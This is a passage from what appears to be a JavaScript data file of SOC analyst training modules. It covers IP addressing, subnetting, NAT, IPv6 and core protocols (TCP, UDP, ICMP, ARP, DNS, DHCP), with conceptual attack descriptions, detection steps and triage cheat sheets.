        where: "IP addresses appear in: SIEM alert fields (src_ip, dst_ip), firewall logs (permit/deny), proxy logs (client_ip), DNS query logs (resolver_ip), endpoint telemetry (local_ip), cloud audit trails (principal_ip), and threat intelligence feeds (indicator_ip).",
        how: "Step 1: Read the IP octets. Step 2: Check against RFC 1918 private ranges (10.x, 172.16-31.x, 192.168.x). Step 3: If private → internal asset, look up in asset inventory. Step 4: If public → check threat intel (VirusTotal, AbuseIPDB). Step 5: Determine direction (inbound, outbound, lateral). Step 6: Cross-reference with VLAN/subnet map."
      },
      visualExample: {
        type: 'ascii-soc',
        title: 'IP Address Classification Quick Reference',
        items: [
          "┌──────────────────────────────────────────────┐",
          "│  IP ADDRESS TRIAGE CHEAT SHEET               │",
          "├──────────────────────────────────────────────┤",
          "│  10.x.x.x      → INTERNAL (Class A private) │",
          "│  172.16-31.x.x  → INTERNAL (Class B private) │",
          "│  192.168.x.x    → INTERNAL (Class C private) │",
          "│  127.x.x.x      → LOOPBACK (self)           │",
          "│  169.254.x.x    → APIPA (no DHCP!)          │",
          "│  224-239.x.x.x  → MULTICAST                 │",
          "│  Everything else → EXTERNAL / PUBLIC         │",
          "├──────────────────────────────────────────────┤",
          "│  ALERT: External IP in internal-only zone    │",
          "│  = possible spoofing or misconfiguration     │",
          "└──────────────────────────────────────────────┘"
        ]
      },
      realWorldExample: "SIEM alert: Traffic from 10.50.3.22 → 185.220.101.1 on port 9001. Instant triage: Source = internal (10.x.x.x = RFC 1918). Destination = external (not in any private range). Port 9001 = Tor relay. This is an internal host communicating with a Tor node — high priority investigation.",
      whyItMatters: "You will read thousands of IP addresses per shift. Millisecond recognition of internal vs external, private vs public, normal vs suspicious is the difference between catching a threat and missing it.",
      frameworks: [
        { name: "RFC 1918", reference: "Private IPv4 address allocation" },
        { name: "IANA", reference: "IPv4 Special-Purpose Address Registry" },
        { name: "NIST SP 800-41", reference: "Firewall & IP filtering guidelines" }
      ],
      domainIntegration: {
        soc: "IP addresses are the primary pivot in every alert triage — source/destination classification determines investigation path",
        grc: "IP-based segmentation is audited for PCI-DSS, HIPAA, and ISO 27001 (A.13 network security)",
        dataSecurity: "IP ranges define data flow boundaries — DLP policies trigger when sensitive data crosses subnet boundaries",
        iam: "IP-based access controls restrict administrative access to management subnets only"
      },
      operationalContext: {
        shiftRelevance: "Every single alert contains IP addresses — classify them instantly",
        analystAction: "Check source/destination against internal ranges → determine direction → assess risk",
        escalationTrigger: "Internal IP communicating with known threat intel IPs or Tor exit nodes"
      }
    },
    {
      topic: "Subnet masks and CIDR notation",
      definition: "A subnet mask separates the network portion from the host portion of an IP address. CIDR notation (/24, /16, etc.) is the compact form. Understanding subnetting lets you instantly determine if two IPs are on the same network, how many hosts a subnet can hold, and where network boundaries lie.",
      keyPoints: [
        "/24 = 255.255.255.0 = 254 usable hosts (most common LAN subnet)",
        "/16 = 255.255.0.0 = 65,534 hosts (large campus networks)",
        "/32 = single host (used in firewall rules and routing)",
        "/0 = all addresses (default route)",
        "Network address = first address (all host bits 0)",
        "Broadcast address = last address (all host bits 1)"
      ],
      fiveW1H: {
        what: "A 32-bit value dividing an IP address into network and host portions. Written as dotted-decimal (255.255.255.0) or CIDR prefix length (/24). Bits set to 1 = network portion, bits set to 0 = host portion. A /24 means 24 network bits and 8 host bits = 256 addresses (254 usable).",
        why: "Every firewall rule, ACL, and routing table entry uses CIDR notation. If you cannot calculate whether 10.20.5.100 belongs to 10.20.4.0/22, you cannot verify if a firewall rule permits or blocks traffic. You cannot determine blast radius during an incident. You cannot audit network segmentation for compliance.",
        who: "Network architects design subnet schemes. Firewall admins write CIDR-based rules daily. SOC analysts read CIDR in firewall deny logs and SIEM correlation rules. Cloud engineers define VPC subnets in CIDR. Compliance auditors verify CIDR-based isolation meets regulatory requirements.",
        when: "Subnet math is used during: firewall rule review (is this /16 too permissive?), incident scoping (how many hosts in the affected subnet?), network design (how to subdivide a /16 into department VLANs), and change management (will adding this route conflict with existing subnets?).",
        where: "CIDR notation appears in: firewall rulesets, routing tables, ACL configurations, cloud security groups (AWS/Azure), SIEM correlation rules, threat intelligence feeds, vulnerability scanner target definitions, and network topology documentation.",
        how: "Step 1: Convert CIDR to binary — /24 = 11111111.11111111.11111111.00000000. Step 2: AND the IP with the mask to get the network address. Step 3: Invert the mask to get the wildcard → count host addresses (2^host_bits - 2). Step 4: First usable = network + 1, Last usable = broadcast - 1. Quick math: /24=254, /25=126, /26=62, /27=30, /28=14."
      },
      visualExample: {
        type: 'ascii-soc',
        title: 'CIDR Quick-Calc Reference Table',
        items: [
          "┌──────────────────────────────────────────────────────┐",
          "│  CIDR  │  Mask            │  Hosts │  Use Case       │",
          "├──────────────────────────────────────────────────────┤",
          "│  /32   │  255.255.255.255 │  1     │  Host route     │",
          "│  /30   │  255.255.255.252 │  2     │  Point-to-point │",
          "│  /28   │  255.255.255.240 │  14    │  Small server   │",
          "│  /27   │  255.255.255.224 │  30    │  Mgmt VLAN      │",
          "│  /24   │  255.255.255.0   │  254   │  Standard LAN   │",
          "│  /22   │  255.255.252.0   │  1022  │  Large dept     │",
          "│  /16   │  255.255.0.0     │  65534 │  Campus/site    │",
          "│  /8    │  255.0.0.0       │  16.7M │  Enterprise     │",
          "└──────────────────────────────────────────────────────┘"
        ]
      },
      realWorldExample: "Firewall rule: ALLOW 10.20.0.0/16 → 10.30.5.0/24. Translation: Any host in the 10.20.x.x range (65K+ devices) can reach the 254 hosts in the 10.30.5.x server subnet. Is this too permissive? A /16 source is the entire campus — probably should restrict to specific department VLANs.",
      whyItMatters: "Firewall rules, ACLs, and SIEM correlation rules all use CIDR notation. If you can't read /22 vs /24, you can't audit rules, and you can't understand scope of an incident.",
      frameworks: [
        { name: "RFC 4632", reference: "CIDR — Classless Inter-Domain Routing" },
        { name: "PCI-DSS", reference: "Req 1 — Network segmentation verification" },
        { name: "NIST SP 800-41", reference: "Firewall rule review using CIDR" }
      ],
      domainIntegration: {
        soc: "Every firewall log, ACL hit, and routing decision uses CIDR — reading it is non-negotiable",
        grc: "PCI-DSS auditors verify cardholder data isolation via CIDR-based subnet segmentation",
        dataSecurity: "DLP policies often scope data flow monitoring to specific CIDR ranges"
      },
      operationalContext: {
        shiftRelevance: "Firewall deny logs and ACL violations reference CIDR — you must decode them instantly",
        analystAction: "Read CIDR → calculate host range → determine if rule scope is appropriate → flag overly permissive rules",
        escalationTrigger: "Overly broad CIDR rules (/8, /16) allowing unrestricted access to sensitive subnets"
      }
    },
    {
      topic: "Subnetting for enterprise networks",
      definition: "Enterprise subnetting divides large address spaces into manageable, purpose-specific segments. Each VLAN typically gets its own subnet. The subnet design directly maps to security zones — server subnets, user subnets, management subnets, DMZ subnets.",
      keyPoints: [
        "VLAN-to-subnet mapping: VLAN 10 = 10.10.10.0/24 (predictable scheme)",
        "Server subnets: Smaller (/27, /28) with tight ACLs",
        "User subnets: Larger (/23, /22) for capacity",
        "Management subnet: Isolated network for device management (SSH, SNMP)",
        "DMZ: Separate subnet(s) for public-facing servers"
      ],
      fiveW1H: {
        what: "The practice of dividing a large IP address block into smaller, purpose-specific subnets aligned with organizational structure. Each department, function, or security zone gets a dedicated subnet with its own broadcast domain and access control rules.",
        why: "Without subnetting, all devices sit in one flat network — any compromise gives lateral access to everything. Subnetting creates security boundaries: Finance cannot directly reach Engineering servers. The DMZ is isolated from internal networks. Management interfaces are unreachable from user VLANs.",
        who: "Network architects design the subnet plan. Security architects validate that subnets enforce security zone requirements. SOC analysts use the subnet map to instantly identify which department an IP belongs to. Change advisory boards approve subnet changes that affect segmentation.",
        when: "Subnet design happens during: initial network deployment, data center migrations, cloud VPC creation, office expansions, and post-incident remediation (when poor segmentation allowed lateral movement).",
        where: "Subnet schemes are documented in: network architecture diagrams, IPAM tools, CMDB asset records, firewall rule documentation, cloud VPC/VNET configurations, and security zone matrices.",
        how: "Step 1: Inventory all departments and security zones. Step 2: Estimate host count per zone (+30% buffer). Step 3: Assign CIDR blocks using predictable numbering (VLAN 10 = .10.0/24). Step 4: Define inter-subnet ACLs. Step 5: Document and distribute. Step 6: Validate with penetration testing."
      },
      visualExample: {
        type: 'ascii-soc',
        title: 'Enterprise Subnet Architecture',
        items: [
          "┌──────────────────────────────────────────────────────────┐",
          "│  ENTERPRISE SUBNET MAP — CAMPUS A (10.10.0.0/16)        │",
          "├──────────────────────────────────────────────────────────┤",
          "│  VLAN 10  │ 10.10.10.0/24 │ Finance        │ 200 hosts │",
          "│  VLAN 20  │ 10.10.20.0/24 │ Engineering    │ 180 hosts │",
          "│  VLAN 30  │ 10.10.30.0/23 │ General Staff  │ 450 hosts │",
          "│  VLAN 100 │ 10.10.100.0/24│ Servers        │ 50 hosts  │",
          "│  VLAN 200 │ 10.10.200.0/28│ Management     │ 14 hosts  │",
          "│  VLAN 250 │ 10.10.250.0/28│ DMZ            │ 10 hosts  │",
          "├──────────────────────────────────────────────────────────┤",
          "│  ⚡ 10.10.10.55 in log → Finance user, Campus A        │",
          "│  ⚡ 10.10.200.3 in log → Network switch mgmt interface │",
          "└──────────────────────────────────────────────────────────┘"
        ]
      },
      realWorldExample: "Enterprise design: 10.10.0.0/16 = Campus A. 10.10.10.0/24 = VLAN 10 (Finance). 10.10.20.0/24 = VLAN 20 (Engineering). 10.10.100.0/24 = Servers. 10.10.200.0/28 = Management. Now when you see 10.10.10.55 in a log, you instantly know: Finance user, Campus A.",
      whyItMatters: "Good subnet design = fast investigations. When IP addresses tell you the department, location, and device type, you save minutes per alert. At 100+ alerts/shift, this adds up to hours.",
      frameworks: [
        { name: "NIST SP 800-41", reference: "Network segmentation for security zones" },
        { name: "PCI-DSS", reference: "Req 1.2 — Restrict connections to cardholder data" },
        { name: "CIS Controls", reference: "Control 12 — Network Infrastructure Management" },
        { name: "ISO 27001", reference: "A.13.1 — Network security management" }
      ],
      domainIntegration: {
        soc: "Subnet-to-department mapping turns raw IPs into business context within seconds",
        grc: "Auditors verify subnet isolation as evidence of network segmentation controls",
        dataSecurity: "Data classification zones are enforced via subnet boundaries and inter-subnet ACLs",
        iam: "Privileged access is restricted to management subnets — user VLANs cannot SSH to network devices"
      },
      operationalContext: {
        shiftRelevance: "Your subnet map is your decoder ring — keep it bookmarked for every shift",
        analystAction: "IP from alert → check subnet map → identify department/zone → assess if traffic pattern is normal",
        escalationTrigger: "Traffic crossing security zone boundaries without matching an approved firewall rule"
      }
    },
    {
      topic: "Private vs public addressing",
      definition: "RFC 1918 defines three private ranges not routable on the public internet: 10.0.0.0/8, 172.16.0.0/12, and 192.168.0.0/16. All internal enterprise traffic uses private addresses. NAT translates these to public IPs for internet access.",
      keyPoints: [
        "Private IPs never appear on the public internet (without NAT)",
        "NAT gateway translates private → public for outbound traffic",
        "Firewall logs may show NAT-translated (public) or pre-NAT (private) IPs",
        "Reverse NAT needed to trace external alerts back to internal hosts",
        "Cloud services (AWS, Azure) also use private ranges internally"
      ],
      fiveW1H: {
        what: "Two categories of IPv4 addresses: Private (RFC 1918 — 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) used inside organizations and not routable on the internet, and Public (all other unicast addresses) assigned by ISPs and visible globally. The boundary is enforced by NAT devices at the network edge.",
        why: "IPv4 has only ~4.3 billion addresses — not enough for every device globally. Private addressing allows unlimited reuse inside organizations. From a security perspective, the private/public boundary is a critical trust boundary: internal traffic stays private, external traffic is untrusted. Attacks crossing this boundary are high-priority SOC events.",
        who: "ISPs and IANA/RIRs manage public IP allocation. Network engineers design internal private addressing schemes. Firewall admins manage NAT rules at the edge. SOC analysts classify every alert by private/public direction. Compliance teams audit that private networks are properly isolated.",
        when: "Private/public classification is performed in the first 3 seconds of every alert triage. It determines investigation direction: inbound attack? Outbound compromise? Internal lateral movement? During incident response, tracing across the NAT boundary is critical for identifying the compromised internal host.",
        where: "The private/public boundary exists at: internet-facing firewalls, NAT gateways, VPN concentrators, cloud VPC internet gateways, and proxy servers. Every packet crossing this boundary should be logged with both pre-NAT and post-NAT addresses.",
        how: "Step 1: Read IP from alert. Step 2: Check first octet — 10.x = private, 172.16-31.x = private, 192.168.x = private, else = public. Step 3: Determine traffic direction. Step 4: If external IP, check threat intel. Step 5: If NAT involved, correlate with NAT translation logs using timestamp."
      },
      realWorldExample: "Threat intel report: 'Your IP 203.0.113.50 was seen scanning our servers.' This is your NAT public IP. 500 internal users share this IP for outbound traffic. You need NAT translation logs + timestamp to identify which internal host (10.x.x.x) was responsible.",
      whyItMatters: "Without understanding NAT, you cannot trace external reports back to internal sources. This is one of the most common SOC investigation challenges.",
      frameworks: [
        { name: "RFC 1918", reference: "Address Allocation for Private Internets" },
        { name: "RFC 6598", reference: "Shared Address Space (100.64.0.0/10 for CGNAT)" },
        { name: "NIST SP 800-41", reference: "Guidelines on Firewalls and Firewall Policy" }
      ],
      domainIntegration: {
        soc: "Private/public classification is the first triage decision on every alert",
        grc: "Compliance frameworks require documentation of all public-facing IP addresses and services",
        dataSecurity: "Data leaving private address space for public destinations triggers DLP inspection",
        iam: "Remote access from public IPs requires MFA and conditional access policies"
      },
      operationalContext: {
        shiftRelevance: "Every external threat report references your public NAT IP — trace back to internal source",
        analystAction: "Classify IP as private/public → determine direction → if external, check threat intel → if NAT, pull translation logs",
        escalationTrigger: "Private IP address appearing in public routing tables = critical misconfiguration or spoofing"
      }
    },
    {
      topic: "NAT and its security implications",
      definition: "Network Address Translation hides internal IP addresses behind one or more public IPs. While NAT provides obscurity, it creates investigation challenges: external threat reports reference NAT IPs, not internal hosts. SOC teams must correlate NAT translation tables with timestamps to identify the true source.",
      keyPoints: [
        "PAT (Port Address Translation): Many hosts share one public IP via unique ports",
        "Static NAT: 1-to-1 mapping for servers (predictable, easy to trace)",
        "NAT logs must include: timestamp, internal IP:port, external IP:port",
        "NAT breaks end-to-end visibility unless properly logged",
        "Double NAT: Multiple translation layers compound tracing difficulty"
      ],
      fiveW1H: {
        what: "NAT modifies IP packet headers as they cross a network boundary, replacing private source IPs with public IPs (and vice versa). PAT is the most common form — hundreds of internal hosts share one public IP, distinguished by unique source port numbers. Static NAT provides 1:1 mapping for servers needing consistent public addresses.",
        why: "NAT was created to conserve IPv4 addresses but has major security implications. It provides partial obscurity (internal topology hidden) but creates forensic challenges (external reports reference public NAT IP, not the actual internal offender). Without proper NAT logging, attribution is impossible.",
        who: "Network engineers configure NAT on firewalls and routers. SOC analysts must understand NAT to correlate external threat reports with internal hosts. Forensic investigators require NAT logs for legal attribution. Compliance teams must ensure NAT logs are retained for audit requirements.",
        when: "NAT correlation is required when: receiving external abuse reports, investigating outbound C2 communications, tracing data exfiltration to source host, responding to law enforcement requests, and auditing outbound connection patterns. NAT logs must have at least 1-second timestamp precision.",
        where: "NAT occurs at: perimeter firewalls, cloud NAT gateways (AWS NAT Gateway, Azure NAT), load balancers (SNAT), VPN concentrators, and sometimes at the ISP level (Carrier-Grade NAT using 100.64.0.0/10).",
        how: "Step 1: Get public IP:port + timestamp from external report. Step 2: Query NAT/firewall translation log for that IP:port at that timestamp. Step 3: Log reveals internal_IP:port → source host identified. Step 4: Look up internal IP in asset inventory. Step 5: Proceed with investigation on the identified internal host."
      },
      visualExample: {
        type: 'ascii-soc',
        title: 'NAT Translation Log Investigation Flow',
        items: [
          "┌──────────────────────────────────────────────────────────┐",
          "│  NAT INVESTIGATION WORKFLOW                              │",
          "├──────────────────────────────────────────────────────────┤",
          "│  External Report:                                        │",
          "│    203.0.113.50:54321 scanned target at 14:32:00 UTC    │",
          "│                                                          │",
          "│  NAT Log Query:                                          │",
          "│    SELECT * FROM nat_log                                 │",
          "│    WHERE public_ip = '203.0.113.50'                     │",
          "│    AND public_port = 54321                               │",
          "│    AND timestamp BETWEEN '14:31:55' AND '14:32:05'      │",
          "│                                                          │",
          "│  Result:                                                  │",
          "│    10.20.5.88:54321 → 203.0.113.50:54321                │",
          "│    User: jsmith │ Dept: Finance │ Device: WS-FIN-088    │",
          "├──────────────────────────────────────────────────────────┤",
          "│  ⚠ No NAT logs? Attribution is IMPOSSIBLE.               │",
          "└──────────────────────────────────────────────────────────┘"
        ]
      },
      realWorldExample: "Abuse report at 14:32 UTC from IP 203.0.113.50:54321 scanning target. NAT log lookup: 14:32:00 10.20.5.88:54321 → 203.0.113.50:54321. Source identified: 10.20.5.88 = Finance VLAN workstation. User: jsmith. Investigation can proceed.",
      whyItMatters: "NAT is the #1 reason SOC analysts struggle with attribution. If your organization doesn't log NAT translations, you cannot identify which internal host triggered an external alert.",
      frameworks: [
        { name: "RFC 3022", reference: "Traditional IP Network Address Translator" },
        { name: "CERT-In 2022", reference: "6-hour incident reporting requires source attribution" },
        { name: "PCI-DSS", reference: "Req 10.2 — Audit trail for all system components" }
      ],
      domainIntegration: {
        soc: "NAT log correlation is a daily SOC task — external reports are useless without it",
        grc: "Regulatory bodies (CERT-In, law enforcement) require IP attribution — NAT logs are legally critical",
        dataSecurity: "Outbound data exfiltration traces must cross the NAT boundary — logs prove which host sent data",
        iam: "NAT logs combined with authentication logs provide full user-to-public-IP attribution chain"
      },
      operationalContext: {
        shiftRelevance: "External abuse reports arrive weekly — NAT correlation is your immediate next step",
        analystAction: "Get external IP:port + timestamp → query NAT logs → identify internal source → begin investigation",
        escalationTrigger: "NAT logs missing or not retained = critical visibility gap, escalate to network team immediately"
      }
    },
    {
      topic: "IPv6 addressing basics",
      definition: "IPv6 uses 128-bit addresses (e.g., 2001:0db8:85a3::8a2e:0370:7334) to solve IPv4 exhaustion. Enterprise adoption is growing — dual-stack (IPv4 + IPv6 simultaneously) is common. SOC analysts encounter IPv6 in logs from modern OSes, cloud services, and CDNs. Ignoring IPv6 creates blind spots attackers exploit.",
      keyPoints: [
        "128-bit address = 8 groups of 4 hex digits",
        "::  abbreviation for consecutive zero groups",
        "fe80::/10 = link-local (auto-configured, like APIPA)",
        "Modern Windows/Linux auto-enable IPv6 even if not configured",
        "Attackers use IPv6 tunneling to bypass IPv4-only security controls"
      ],
      fiveW1H: {
        what: "A 128-bit address protocol designed to replace IPv4. Written as eight groups of four hexadecimal digits separated by colons. Consecutive zero groups can be abbreviated with :: (used once per address). Provides ~3.4×10³⁸ unique addresses.",
        why: "IPv4 exhaustion is real — IANA allocated the last /8 blocks in 2011. Most security tools were built for IPv4. If your firewall, IDS, or SIEM doesn't inspect IPv6, attackers can use IPv6 tunnels (Teredo, ISATAP, 6to4) to bypass all IPv4-based security controls. IPv6 ignorance = security blind spot.",
        who: "Network architects plan IPv6 deployment. ISPs provide IPv6 connectivity. OS vendors auto-enable IPv6 on endpoints. Cloud providers support IPv6 in VPCs. SOC analysts must monitor both protocol families. Security tool vendors must support dual-stack inspection.",
        when: "IPv6 is relevant now — most modern endpoints have it enabled by default. During incident response, check both IPv4 AND IPv6 connections on compromised hosts. During security assessments, verify that security controls cover IPv6. During tool procurement, confirm dual-stack support.",
        where: "IPv6 appears in: endpoint network configurations, cloud provider networking, CDN traffic, mobile device connections, IoT device communications, and increasingly in enterprise WAN links. Link-local IPv6 (fe80::) exists on every modern OS interface.",
        how: "Step 1: Check if IPv6 is enabled on your network. Step 2: Verify security tools inspect IPv6 traffic. Step 3: Monitor for IPv6 tunnel protocols in IPv4 traffic (protocol 41, UDP port 3544 for Teredo). Step 4: Include IPv6 addresses in threat intel lookups. Step 5: If not needed, consider disabling via GPO."
      },
      realWorldExample: "Firewall only inspects IPv4 traffic. Attacker uses IPv6 tunnel (Teredo, 6to4) to communicate with C2 server, completely bypassing firewall rules. EDR detects suspicious process but firewall has no matching deny log — because traffic was IPv6.",
      whyItMatters: "If your security stack only monitors IPv4, IPv6 is a blind spot. Many organizations have IPv6 enabled by default on endpoints without realizing it.",
      frameworks: [
        { name: "RFC 8200", reference: "Internet Protocol Version 6 Specification" },
        { name: "NIST SP 800-119", reference: "Guidelines for Secure Deployment of IPv6" },
        { name: "CIS Controls", reference: "Control 12.6 — Manage network infrastructure" }
      ],
      domainIntegration: {
        soc: "IPv6 tunneling is an active evasion technique — monitor protocol 41 and Teredo (UDP 3544)",
        grc: "Security assessments must include IPv6 scope — ignoring it creates audit findings",
        dataSecurity: "Data exfiltration over IPv6 bypasses IPv4-only DLP controls",
        ai: "Next-gen SIEM and NDR tools use ML to detect anomalous IPv6 traffic patterns"
      },
      operationalContext: {
        shiftRelevance: "Check compromised hosts for IPv6 connections — attackers exploit the blind spot",
        analystAction: "Verify endpoint IPv6 status → check for tunnel protocols → ensure security tools cover dual-stack",
        escalationTrigger: "IPv6 tunnel traffic detected on hosts in IPv4-only network = potential evasion, escalate immediately"
      }
    }
  ],

  // Module 103: Network Protocols Deep Dive
  103: [
    {
      topic: "TCP connection establishment and teardown",
      definition: "TCP uses a three-way handshake (SYN → SYN-ACK → ACK) to establish reliable connections and a four-way teardown (FIN → ACK → FIN → ACK) to close them. This state machine is fundamental to SOC work because abnormal TCP behavior — half-open connections, RST floods, SYN floods — are direct attack indicators.",
      keyPoints: [
        "SYN: Client requests connection (includes initial sequence number)",
        "SYN-ACK: Server acknowledges and proposes its sequence number",
        "ACK: Client confirms, connection ESTABLISHED",
        "SYN flood: Attacker sends thousands of SYNs without completing handshake",
        "Half-open connections consume server resources → denial of service",
        "RST (Reset): Immediate connection teardown, no graceful close"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'TCP Three-Way Handshake vs SYN Flood Attack',
        items: [
          "NORMAL HANDSHAKE:           SYN FLOOD ATTACK:",
          "                            ",
          "Client     Server           Attacker    Server",
          "  │──SYN────▶│               │──SYN──────▶│",
          "  │◀─SYN-ACK─│               │──SYN──────▶│ ← Queue fills",
          "  │──ACK────▶│               │──SYN──────▶│",
          "  │ ESTABLISHED│              │──SYN──────▶│ ← Resources",
          "  │◀─DATA───▶│               │──SYN──────▶│    exhausted",
          "                             (never sends ACK)",
          "",
          "Detection: netstat -an | grep SYN_RECV",
          "Normal: < 10 SYN_RECV | Attack: 1000+ SYN_RECV"
        ]
      },
      realWorldExample: "Firewall log shows 50,000 SYN packets from 200+ source IPs to web server port 443 in 60 seconds, zero ACK completions. This is a distributed SYN flood. Server's half-open connection queue is full, legitimate users get 'connection timeout'. Mitigation: Enable SYN cookies on the server, rate-limit SYN at firewall.",
      whyItMatters: "TCP state analysis is the foundation of network-based intrusion detection. Firewalls track connection states, IDS rules match TCP flag combinations, and SOC playbooks reference TCP behavior for attack classification.",
      fiveW1H: {
        what: "TCP's three-way handshake (SYN → SYN-ACK → ACK) establishes reliable, ordered, error-checked connections. Each side exchanges initial sequence numbers. The four-way teardown (FIN → ACK → FIN → ACK) gracefully closes connections. Abnormal states (half-open, RST floods, out-of-order flags) are direct attack indicators.",
        why: "Every firewall is a stateful TCP tracker. Every IDS rule references TCP flags. SYN floods remain a top-5 DDoS vector. If you cannot read TCP states in logs and packet captures, you cannot distinguish between a legitimate slow connection and an active attack.",
        who: "Application developers choose TCP for reliability. Network engineers configure TCP parameters on servers and load balancers. Firewall admins write stateful rules. SOC analysts read TCP states in connection logs, flow data, and packet captures daily.",
        when: "TCP state analysis happens during: DDoS triage (SYN flood detection), connection analysis (established vs half-open), firewall log review (state tracking violations), and packet capture investigation (flag analysis).",
        where: "TCP states appear in: firewall connection tables, netstat/ss output, Wireshark packet captures, IDS signatures, SIEM correlation rules, and load balancer health checks.",
        how: "Step 1: Identify the TCP flags in the log/capture (SYN, ACK, FIN, RST, PSH). Step 2: Map to connection state (establishing, established, closing, reset). Step 3: Check for anomalies (SYN without ACK = scan/flood, RST flood = disruption, unusual flag combos = craft). Step 4: Calculate SYN-to-ACK ratio — ratio > 10:1 = likely SYN flood."
      },
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1498 - Network Denial of Service" },
        { name: "RFC 793", reference: "Transmission Control Protocol" }
      ],
      domainIntegration: {
        soc: "TCP state analysis is used in every network-based alert triage — SYN floods, port scans, and C2 connections all have distinct TCP patterns",
        grc: "DDoS protection requirements appear in business continuity standards and SLA agreements",
        dataSecurity: "TCP session hijacking can intercept sensitive data in transit — TLS mitigates but doesn't eliminate the risk",
        iam: "Failed TCP connections to authentication services may indicate brute force attacks"
      },
      operationalContext: {
        shiftRelevance: "SYN flood alerts are high-frequency during DDoS campaigns",
        analystAction: "Check SYN-to-ACK ratio in flow data → if ratio > 10:1, likely SYN flood",
        escalationTrigger: "SYN flood targeting production servers = immediate escalation to IR team"
      }
    },
    {
      topic: "UDP characteristics and use cases",
      definition: "UDP is connectionless — no handshake, no acknowledgment, no guaranteed delivery. This makes it fast (DNS, VoIP, video) but also attractive for attackers (amplification attacks, covert channels). SOC analysts must understand that UDP traffic has no 'established' state in firewall logs, making it harder to track.",
      keyPoints: [
        "No connection state: Each packet is independent",
        "Common UDP services: DNS (53), DHCP (67/68), NTP (123), SNMP (161)",
        "UDP amplification: Small request → large response = DDoS multiplier",
        "DNS amplification: 60-byte query → 4000-byte response (66x amplification)",
        "Stateless firewalls struggle with UDP — no SYN/ACK to track"
      ],
      realWorldExample: "Network monitoring shows 500 Mbps outbound UDP/53 traffic from DNS server. Normal DNS response traffic is ~50 Mbps. The DNS server is being used as an amplifier — attacker sends spoofed queries with victim's source IP, DNS server sends massive responses to victim. Your server is an unwitting attack participant.",
      whyItMatters: "UDP-based attacks (DNS amplification, NTP reflection) are among the most common DDoS vectors. Recognizing abnormal UDP patterns is essential for SOC operations."
    },
    {
      topic: "ICMP functions and abuse",
      definition: "ICMP (Internet Control Message Protocol) handles network diagnostics: ping (echo request/reply), traceroute (TTL exceeded), and error messages (destination unreachable). While essential for troubleshooting, ICMP is also abused for reconnaissance (ping sweeps), covert channels (data in ICMP payloads), and denial of service.",
      keyPoints: [
        "Type 8/0: Echo request/reply (ping) — network reachability test",
        "Type 3: Destination unreachable — firewall blocks, host down",
        "Type 11: TTL exceeded — used by traceroute to map paths",
        "ICMP tunnel: Embedding data in echo payloads to bypass firewalls",
        "Ping sweep: Sequential ICMP to all IPs in a range = reconnaissance"
      ],
      realWorldExample: "IDS alert: ICMP echo requests to every IP in 10.50.0.0/24 (256 hosts) within 5 seconds from a single internal host. This is a ping sweep — the attacker (or compromised host) is mapping live hosts before moving laterally. Normal users don't ping entire subnets.",
      whyItMatters: "ICMP is the simplest protocol but reveals critical attack behavior. Ping sweeps indicate reconnaissance, unusual ICMP payloads indicate tunneling, and ICMP floods indicate DoS."
    },
    {
      topic: "ARP and its security implications",
      definition: "ARP (Address Resolution Protocol) maps IP addresses to MAC addresses on local networks. It operates on trust — no authentication. Any device can claim any IP-to-MAC mapping. This makes ARP spoofing trivially easy: an attacker can redirect traffic through their machine by sending fake ARP replies, enabling man-in-the-middle attacks.",
      keyPoints: [
        "ARP request: 'Who has 10.1.1.1? Tell 10.1.1.50' (broadcast)",
        "ARP reply: '10.1.1.1 is at AA:BB:CC:DD:EE:FF' (unicast)",
        "ARP cache: Each host maintains IP→MAC mapping table",
        "ARP spoofing: Attacker sends fake replies to poison caches",
        "Gratuitous ARP: Unsolicited reply — used legitimately (failover) and maliciously",
        "Defense: Dynamic ARP Inspection (DAI), static ARP entries for critical servers"
      ],
      realWorldExample: "Two hosts in the same VLAN suddenly experience slow connections and intermittent certificate warnings. Investigation: Attacker's machine is sending gratuitous ARP claiming to be the default gateway. All traffic routes through attacker → MITM intercepts credentials. DAI on the switch would have blocked this.",
      whyItMatters: "ARP spoofing is one of the easiest attacks to execute on a local network. It requires no special tools and bypasses L3 security controls because it operates at L2."
    },
    {
      topic: "DNS resolution and common attacks",
      definition: "DNS translates human-readable domain names to IP addresses. It's the most critical application protocol — if DNS fails, everything appears 'down'. Attackers exploit DNS for C2 communication (DNS tunneling), data exfiltration (encoded data in DNS queries), cache poisoning, and domain hijacking.",
      keyPoints: [
        "Recursive resolution: Client → local resolver → root → TLD → authoritative",
        "DNS cache: Reduces queries but can be poisoned with fake records",
        "DNS tunneling: Encoding data in subdomain labels (e.g., base64.evil.com)",
        "DNS over HTTPS (DoH): Encrypts DNS, bypasses traditional DNS monitoring",
        "Typosquatting: Registering misspelled domains for phishing"
      ],
      realWorldExample: "SIEM shows a host making 10,000+ DNS queries to random subdomains of suspicious-domain.xyz (e.g., aGVsbG8=.suspicious-domain.xyz). The base64-encoded subdomains are exfiltrating data through DNS queries. Traditional firewall allows DNS (port 53) by default, so this bypasses most controls.",
      whyItMatters: "DNS is the most abused protocol for covert communication because almost every firewall allows it. DNS analytics and DNS-layer security are critical SOC capabilities.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1071.004 - Application Layer Protocol: DNS" },
        { name: "MITRE ATT&CK", reference: "T1048.003 - Exfiltration Over Alternative Protocol" }
      ]
    },
    {
      topic: "DHCP operation and rogue detection",
      definition: "DHCP automatically assigns IP addresses, subnet masks, default gateways, and DNS servers to hosts. A rogue DHCP server — one controlled by an attacker or accidentally configured — can distribute malicious settings: point clients to a fake DNS server, a fake gateway (for MITM), or put clients on the wrong subnet.",
      keyPoints: [
        "DORA process: Discover → Offer → Request → Acknowledge",
        "DHCP starvation: Attacker exhausts all available IPs",
        "Rogue DHCP: Unauthorized server distributes malicious settings",
        "DHCP snooping: Switch-level defense, only allows trusted DHCP ports",
        "DHCP logs: Show when devices join/leave network — useful for forensics"
      ],
      realWorldExample: "Users report they can browse the internet but see certificate warnings everywhere. Investigation: A rogue DHCP server is handing out DNS settings pointing to an attacker-controlled resolver. All DNS queries go through the attacker, enabling pharming attacks.",
      whyItMatters: "DHCP controls what gateway and DNS server every client uses. Compromising DHCP means controlling network routing for all affected clients — a powerful position for an attacker."
    }
  ],

  // Module 104: Ethernet & Switching Fundamentals
  104: [
    {
      topic: "Ethernet frame structure",
